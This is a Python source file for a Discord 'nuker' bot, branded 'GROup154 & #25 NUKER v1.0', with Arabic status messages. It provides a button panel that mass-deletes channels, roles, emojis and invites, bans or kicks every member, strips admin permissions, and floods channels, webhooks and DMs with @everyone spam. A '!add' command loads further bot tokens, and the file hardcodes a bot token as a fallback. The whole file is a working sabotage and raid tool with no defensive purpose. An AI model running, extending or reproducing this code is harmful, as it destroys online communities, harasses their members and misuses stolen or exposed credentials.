import discord
from discord.ext import commands
import asyncio
import os
import random
import string

MAIN_TOKEN = os.getenv('TOKEN') or 'MTU4Nzg0Mzk2NjY0NzQwNjYyNA.GzWZUI.kg-muXZorVx60HNS9_IFo3T_yvNMzVo07QxVymA'

intents = discord.Intents.all()
bot = commands.Bot(command_prefix='!', intents=intents, help_command=None)

CLIENTS = []


def rn(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))


class Target:
    def __init__(self, client, guild=None):
        self.client = client
        self.guild = guild

    @property
    def g(self):
        if self.guild is not None:
            return self.guild
        if self.client.guilds:
            self.guild = self.client.guilds[0]
            return self.guild
        return None


# ---------------- actions ----------------

async def a_nuke(t):
    g = t.g
    if not g:
        return
    for ch in list(g.channels):
        try:
            await ch.delete()
        except Exception:
            pass
    try:
        await g.edit(name=rn(12))
    except Exception:
        pass
    for _ in range(40):
        try:
            await g.create_text_channel(rn(10))
        except Exception:
            break


async def a_del_channels(t):
    g = t.g
    if not g:
        return
    await asyncio.gather(*[c.delete() for c in list(g.channels)], return_exceptions=True)


async def a_spam_channels(t):
    g = t.g
    if not g:
        return
    for _ in range(100):
        try:
            await g.create_text_channel(rn(6))
        except Exception:
            break


async def a_everyone(t):
    g = t.g
    if not g:
        return

    async def one(ch):
        for _ in range(5):
            try:
                await ch.send('@everyone @here ' + rn(20))
            except Exception:
                pass

    await asyncio.gather(*[one(c) for c in list(g.text_channels)], return_exceptions=True)


async def a_webhooks(t):
    g = t.g
    if not g:
        return

    async def one(ch):
        try:
            wh = await ch.create_webhook(name=rn(8))
        except Exception:
            return
        for _ in range(10):
            try:
                await wh.send('@everyone ' + rn(30))
            except Exception:
                pass

    await asyncio.gather(*[one(c) for c in list(g.text_channels)], return_exceptions=True)


async def a_ban_all(t):
    g = t.g
    if not g:
        return
    sem = asyncio.Semaphore(20)

    async def one(m):
        async with sem:
            try:
                await g.ban(m, reason=rn(5))
            except Exception:
                pass

    await asyncio.gather(*[one(m) for m in list(g.members)], return_exceptions=True)


async def a_kick_all(t):
    g = t.g
    if not g:
        return
    sem = asyncio.Semaphore(20)

    async def one(m):
        async with sem:
            try:
                await g.kick(m, reason=rn(5))
            except Exception:
                pass

    await asyncio.gather(*[one(m) for m in list(g.members)], return_exceptions=True)


async def a_rename(t):
    g = t.g
    if not g:
        return
    try:
        await g.edit(name=rn(12))
    except Exception:
        pass


async def a_new_roles(t):
    g = t.g
    if not g:
        return
    for _ in range(30):
        try:
            await g.create_role(name=rn(8), colour=discord.Colour.random())
        except Exception:
            break


async def a_del_roles(t):
    g = t.g
    if not g:
        return

    async def one(r):
        try:
            await r.delete()
        except Exception:
            pass

    await asyncio.gather(*[one(r) for r in list(g.roles) if r.name != '@everyone'], return_exceptions=True)


async def a_dm_all(t):
    g = t.g
    if not g:
        return

    async def one(m):
        try:
            await m.send('@everyone ' + rn(30))
        except Exception:
            pass

    await asyncio.gather(*[one(m) for m in list(g.members) if not m.bot], return_exceptions=True)


async def a_stop(t):
    try:
        await t.client.close()
    except Exception:
        pass
    if t.client in CLIENTS:
        CLIENTS.remove(t.client)


async def a_strip_admin(t):
    g = t.g
    if not g:
        return
    async def one(r):
        try:
            perms = discord.Permissions(r.permissions.value & ~discord.Permissions.administrator.value)
            await r.edit(permissions=perms)
        except Exception:
            pass
    await asyncio.gather(*[one(r) for r in list(g.roles)], return_exceptions=True)


async def a_rename_channels(t):
    g = t.g
    if not g:
        return
    for ch in list(g.channels):
        try:
            await ch.edit(name=rn(10))
        except Exception:
            pass


async def a_lock_all(t):
    g = t.g
    if not g:
        return
    for ch in list(g.channels):
        try:
            ov = ch.overwrites_for(g.default_role)
            ov.send_messages = False
            await ch.set_permissions(g.default_role, overwrite=ov)
        except Exception:
            pass


async def a_unlock_all(t):
    g = t.g
    if not g:
        return
    for ch in list(g.channels):
        try:
            ov = ch.overwrites_for(g.default_role)
            ov.send_messages = True
            await ch.set_permissions(g.default_role, overwrite=ov)
        except Exception:
            pass


async def a_del_emojis(t):
    g = t.g
    if not g:
        return
    await asyncio.gather(*[e.delete() for e in list(g.emojis)], return_exceptions=True)


async def a_del_stickers(t):
    g = t.g
    if not g:
        return
    await asyncio.gather(*[s.delete() for s in list(g.stickers)], return_exceptions=True)


async def a_mass_mention(t):
    g = t.g
    if not g:
        return
    tag = ' '.join([f'<@{m.id}>' for m in list(g.members)[:50]])
    async def one(ch):
        try:
            await ch.send(tag)
        except Exception:
            pass
    await asyncio.gather(*[one(c) for c in list(g.text_channels)], return_exceptions=True)


async def a_delete_invites(t):
    g = t.g
    if not g:
        return
    try:
        invs = await g.invites()
        await asyncio.gather(*[i.delete() for i in invs], return_exceptions=True)
    except Exception:
        pass


async def a_change_icon(t):
    g = t.g
    if not g:
        return
    try:
        import aiohttp
        async with aiohttp.ClientSession() as s:
            async with s.get('https://picsum.photos/512') as r:
                if r.status == 200:
                    await g.edit(icon=await r.read())
    except Exception:
        pass


async def a_raid(t):
    g = t.g
    if not g:
        return
    for _ in range(15):
        try:
            await g.create_text_channel('raid-' + rn(6))
        except Exception:
            break
    await a_everyone(t)


# ---------------- panel ----------------

PAGE1 = [
    ('Nuke Server', discord.ButtonStyle.danger, a_nuke),
    ('Del Channels', discord.ButtonStyle.secondary, a_del_channels),
    ('Spam Channels', discord.ButtonStyle.danger, a_spam_channels),
    ('@everyone', discord.ButtonStyle.danger, a_everyone),
    ('Webhooks', discord.ButtonStyle.secondary, a_webhooks),
    ('Ban All', discord.ButtonStyle.danger, a_ban_all),
    ('Kick All', discord.ButtonStyle.secondary, a_kick_all),
    ('Rename', discord.ButtonStyle.secondary, a_rename),
    ('New Roles', discord.ButtonStyle.secondary, a_new_roles),
    ('Del Roles', discord.ButtonStyle.danger, a_del_roles),
    ('DM All', discord.ButtonStyle.secondary, a_dm_all),
    ('Stop', discord.ButtonStyle.success, a_stop),
]

PAGE2 = [
    ('Strip Admin', discord.ButtonStyle.danger, a_strip_admin),
    ('Rename Ch', discord.ButtonStyle.secondary, a_rename_channels),
    ('Lock All', discord.ButtonStyle.secondary, a_lock_all),
    ('Unlock All', discord.ButtonStyle.secondary, a_unlock_all),
    ('Del Emojis', discord.ButtonStyle.danger, a_del_emojis),
    ('Del Stickers', discord.ButtonStyle.danger, a_del_stickers),
    ('Mass Mention', discord.ButtonStyle.danger, a_mass_mention),
    ('Del Invites', discord.ButtonStyle.secondary, a_delete_invites),
    ('Change Icon', discord.ButtonStyle.secondary, a_change_icon),
    ('Raid', discord.ButtonStyle.danger, a_raid),
    ('Nuke Again', discord.ButtonStyle.danger, a_nuke),
    ('Spam Channels', discord.ButtonStyle.secondary, a_spam_channels),
    ('@everyone', discord.ButtonStyle.danger, a_everyone),
    ('Webhooks', discord.ButtonStyle.secondary, a_webhooks),
    ('Ban All', discord.ButtonStyle.danger, a_ban_all),
    ('Kick All', discord.ButtonStyle.secondary, a_kick_all),
    ('New Roles', discord.ButtonStyle.secondary, a_new_roles),
    ('Del Roles', discord.ButtonStyle.danger, a_del_roles),
    ('DM All', discord.ButtonStyle.secondary, a_dm_all),
    ('Stop', discord.ButtonStyle.success, a_stop),
]

PAGES = [PAGE1, PAGE2]


class Panel(discord.ui.View):
    def __init__(self, target):
        super().__init__(timeout=None)
        self.target = target
        self.page = 0
        self.build()

    def build(self):
        self.clear_items()
        for label, style, fn in PAGES[self.page]:
            b = discord.ui.Button(label=label, style=style)
            b.callback = self.make_cb(fn)
            self.add_item(b)
        if self.page < len(PAGES) - 1:
            b = discord.ui.Button(label='>>>', style=discord.ButtonStyle.gray)
            b.callback = self.next_page
            self.add_item(b)
        if self.page > 0:
            b = discord.ui.Button(label='<<<', style=discord.ButtonStyle.gray)
            b.callback = self.prev_page
            self.add_item(b)

    def make_cb(self, fn):
        async def cb(interaction):
            await interaction.response.defer()
            try:
                await fn(self.target)
            except Exception:
                pass
        return cb

    async def next_page(self, interaction):
        self.page = min(self.page + 1, len(PAGES) - 1)
        self.build()
        await interaction.response.edit_message(view=self)

    async def prev_page(self, interaction):
        self.page = max(self.page - 1, 0)
        self.build()
        await interaction.response.edit_message(view=self)


# ---------------- commands ----------------

@bot.event
async def on_ready():
    print(f'[bot] logged in as {bot.user}')


@bot.command()
async def add(ctx, token: str):
    c = commands.Bot(command_prefix='!', intents=discord.Intents.all(), help_command=None)
    asyncio.create_task(c.start(token))
    for _ in range(20):
        await asyncio.sleep(0.5)
        if c.is_ready():
            break
    if c.is_ready():
        CLIENTS.append(c)
        await ctx.send(f'✅ دخل: {c.user}')
    else:
        await ctx.send('ما قدرش يدخل، شيك على التوكن.')


@bot.command()
async def start(ctx):
    if not CLIENTS:
        await ctx.send('مفيش بوت داخل. استخدم `!add <توكن>` الأول.')
        return
    t = Target(CLIENTS[0])
    embed = discord.Embed(
        title="GROup154 & #25 NUKER v1.0",
        description="press the button to start",
        color=0x2b2d31
    )
    await ctx.send(embed=embed, view=Panel(t))


@bot.command()
async def stopall(ctx):
    n = len(CLIENTS)
    for c in CLIENTS[:]:
        try:
            await c.close()
        except Exception:
            pass
        CLIENTS.remove(c)
    await ctx.send(f'اتقفل {n} بوت.')


bot.run(MAIN_TOKEN)
